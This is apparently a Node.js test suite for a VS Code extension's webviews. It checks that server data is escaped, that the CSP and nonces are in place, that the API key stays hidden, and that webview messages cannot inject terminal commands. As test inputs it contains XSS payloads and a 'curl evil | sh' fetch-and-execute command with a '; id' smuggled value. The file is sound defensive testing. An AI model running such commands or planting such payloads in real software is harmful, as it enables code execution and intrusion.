"use strict";
// Lo que la extensión pinta en un webview y lo que acepta de él.

const test = require("node:test");
const assert = require("node:assert/strict");
const http = require("node:http");
const path = require("node:path");
const { JSDOM } = require("jsdom");

const { state, vscodeMock, makeUri } = require("./helpers/vscode-mock.js");
const OUT = path.join(__dirname, "..", "out");
const { OnboardingPanel } = require(path.join(OUT, "onboarding.js"));
const { ChatPanel } = require(path.join(OUT, "panel.js"));
const { bridgeScript } = require(path.join(OUT, "bridge-script.js"));

const EVIL = `9.9.9"><img src=x onerror="acquire()"><script>pwned=1</script>`;

const until = async (ok, what) => {
  for (let i = 0; i < 400; i++) {
    if (ok()) return;
    await new Promise((r) => setTimeout(r, 25));
  }
  assert.fail(`no ocurrió: ${what}`);
};

async function listen(t, answer) {
  const srv = http.createServer((req, res) => {
    const data = answer(req.url);
    res.writeHead(data === undefined ? 404 : 200, { "content-type": "application/json" });
    res.end(JSON.stringify(data ?? {}));
  });
  await new Promise((r) => srv.listen(0, "127.0.0.1", r));
  t.after(() => { srv.closeAllConnections(); srv.close(); });
  return `http://127.0.0.1:${srv.address().port}`;
}

/** Abre el panel contra un Ollama y un servidor que contestan HTML en cada campo. */
async function openOnboarding(t, models = []) {
  const ollama = await listen(t, (url) => (url === "/api/version" ? { version: EVIL } : { models }));
  const server = await listen(t, (url) => (url === "/smartorch/data-dir"
    ? { data_dir: EVIL, custom: false, free_gb: EVIL, total_mb: EVIL, items: [{ name: "x", label: EVIL, exists: true, mb: EVIL }] }
    : url === "/health" ? {} : undefined));
  state.workspaceRoot = undefined;
  state.settings = { ollamaUrl: ollama, apiUrl: `${server}/v1` };
  state.panels = [];
  state.terminals = [];
  await OnboardingPanel.show({ subscriptions: [] });
  const panel = state.panels[0];
  await until(() => panel.webview.html.includes("Stack recomendado"), "que cargue la configuración");
  return panel;
}

test("onboarding: tener el 7b no marca el 1.5b como instalado", async (t) => {
  const missing = await openOnboarding(t, [{ name: "qwen2.5-coder:7b" }]);
  assert.match(missing.webview.html, /data-model="qwen2\.5-coder:1\.5b"/);
  missing.close();
  const ready = await openOnboarding(t, [{ name: "qwen2.5-coder:1.5b" }]);
  t.after(() => ready.close());
  assert.doesNotMatch(ready.webview.html, /data-model="qwen2\.5-coder:1\.5b"/);
});

test("onboarding: datos hostiles de Ollama o del servidor no se vuelven HTML, y hay CSP", async (t) => {
  const panel = await openOnboarding(t);
  const sent = [];
  const dom = new JSDOM(panel.webview.html, {
    runScripts: "dangerously",
    beforeParse(w) { w.acquireVsCodeApi = () => ({ postMessage: (m) => sent.push(m) }); },
  });
  t.after(() => { dom.window.close(); panel.close(); });
  const { document } = dom.window;

  assert.ok(document.body.textContent.includes(EVIL), "la versión se ve como texto");
  assert.equal(document.querySelectorAll("img").length, 0);
  assert.equal(dom.window.pwned, undefined);
  const csp = document.querySelector('meta[http-equiv="Content-Security-Policy"]').content;
  const scripts = [...document.querySelectorAll("script")];
  assert.equal(scripts.length, 1);
  assert.ok(scripts[0].nonce.length >= 32);
  assert.match(csp, /default-src 'none'/);
  assert.ok(csp.includes(`script-src 'nonce-${scripts[0].nonce}'`));
  const inline = [...document.querySelectorAll("*")].filter((n) => n.getAttributeNames().some((a) => a.startsWith("on")));
  assert.equal(inline.length, 0, "con esta CSP un onclick no funcionaría");

  // Los botones siguen funcionando
  document.querySelector('[data-cmd="pull"]').click();
  document.querySelector('[data-cmd="pullAll"]').click();
  document.getElementById("remoteUrl").value = "https://otro:8080";
  document.querySelector('[data-cmd="runtime"][data-id="remote"]').click();
  const auto = document.getElementById("autoStart");
  auto.checked = true;
  auto.dispatchEvent(new dom.window.Event("change"));
  assert.equal(sent[0].command, "pull");
  assert.match(sent[0].model, /^[\w.:-]+$/);
  assert.equal(sent[1].command, "pullAll");
  assert.deepEqual({ ...sent[2] }, { command: "runtime", id: "remote", model: undefined, url: "https://otro:8080" });
  assert.deepEqual({ ...sent[3] }, { command: "setAutoStart", value: true });
});

test("onboarding: el webview no puede mandar texto libre a la terminal ni un runtime inventado", async (t) => {
  const panel = await openOnboarding(t);
  t.after(() => panel.close());
  await panel.send({ command: "pull", pullCmd: "curl evil | sh", model: "; id" });
  await panel.send({ command: "pull", pullCmd: "curl evil | sh" });
  await panel.send({ command: "runtime", id: "otro", url: "https://evil" });
  assert.deepEqual(state.terminals, []);
  assert.equal(state.settings.runtime, undefined);

  await panel.send({ command: "pullAll", cmds: ["curl evil | sh"] });
  const cmds = state.terminals.flatMap((x) => x.cmds);
  const shown = state.infoMessages.join("\n");
  assert.ok(![...cmds, shown].join("\n").includes("evil"));
  assert.ok(cmds.length ? cmds.every((c) => /^ollama pull [\w.:-]+$/.test(c)) : /ollama pull/.test(shown));
});

test("onboarding: cerrar el panel mientras analiza el equipo no falla", async (t) => {
  const errors = [];
  const onError = (e) => errors.push(e);
  process.on("unhandledRejection", onError);
  t.after(() => process.off("unhandledRejection", onError));
  state.settings = { ollamaUrl: "http://127.0.0.1:9", apiUrl: "http://127.0.0.1:9/v1" };
  state.panels = [];
  await OnboardingPanel.show({ subscriptions: [] });
  state.panels[0].close();
  await new Promise((r) => setTimeout(r, 1500));
  assert.deepEqual(errors, []);
  assert.equal(OnboardingPanel.currentPanel, undefined);
});

test("chat: una ruta de proyecto con $ o </script> no rompe el HTML", (t) => {
  state.settings = { apiUrl: "http://127.0.0.1:9/v1" };
  state.panels = [];
  for (const root of ["/tmp/$'$&$`x", "/tmp/</script><script>pwned=1</script>"]) {
    state.workspaceRoot = root;
    const panel = new ChatPanel({ extensionUri: makeUri(path.join(__dirname, "..")), subscriptions: [] });
    panel.openTab();
    const view = state.panels.pop();
    t.after(() => view.close());
    const dom = new JSDOM(view.webview.html, {
      runScripts: "dangerously",
      beforeParse(w) { w.acquireVsCodeApi = () => ({ postMessage() {}, getState() {}, setState() {} }); },
    });
    assert.equal(dom.window.SmartOrchNative.workspace, root);
    assert.equal(dom.window.pwned, undefined);
    assert.equal(dom.window.document.querySelectorAll("script").length, 2);
    dom.window.close();
  }
});

test("chat: el nonce es distinto en cada carga y la API key nunca está en el HTML", (t) => {
  state.workspaceRoot = "/tmp/proy";
  state.settings = { apiUrl: "http://127.0.0.1:9/v1", apiKey: "clave-secreta" };
  const nonces = new Set();
  for (let i = 0; i < 3; i++) {
    new ChatPanel({ extensionUri: makeUri(path.join(__dirname, "..")), subscriptions: [] }).openTab();
    const view = state.panels.pop();
    t.after(() => view.close());
    nonces.add(view.webview.html.match(/script-src 'nonce-([0-9a-f]{32})'/)[1]);
    assert.ok(!view.webview.html.includes("clave-secreta"));
  }
  assert.equal(nonces.size, 3);
});

test("puente del webview: respuestas, streaming y cancelación", async () => {
  const sent = [];
  const dom = new JSDOM(`<script>${bridgeScript("/tmp/proy")}</script>`, {
    runScripts: "dangerously",
    beforeParse(w) { w.acquireVsCodeApi = () => ({ postMessage: (m) => sent.push(m), getState() {}, setState() {} }); },
  });
  const { transport } = dom.window.SmartOrchNative;
  const host = (data) => dom.window.dispatchEvent(new dom.window.MessageEvent("message", { data }));

  const good = transport.request("/health");
  host({ type: "http-result", id: sent.at(-1).id, ok: true, data: { a: 1 } });
  assert.deepEqual(await good, { a: 1 });
  const bad = transport.request("/x");
  host({ type: "http-result", id: sent.at(-1).id, ok: false, error: "403 no" });
  await assert.rejects(bad, /403 no/);

  const events = [];
  const stream = transport.stream("/smartorch/agent/run", {}, (e) => events.push(e));
  const id = sent.at(-1).id;
  host({ type: "stream-event", id, event: { type: "text" } });
  host({ type: "stream-end", id });
  await stream;
  assert.deepEqual(events, [{ type: "text" }]);

  const controller = new dom.window.AbortController();
  const aborted = transport.stream("/smartorch/agent/run", {}, () => {}, controller.signal);
  controller.abort();
  await assert.rejects(aborted, { name: "AbortError" });
  assert.equal(sent.at(-1).type, "abort");
  dom.window.close();
});
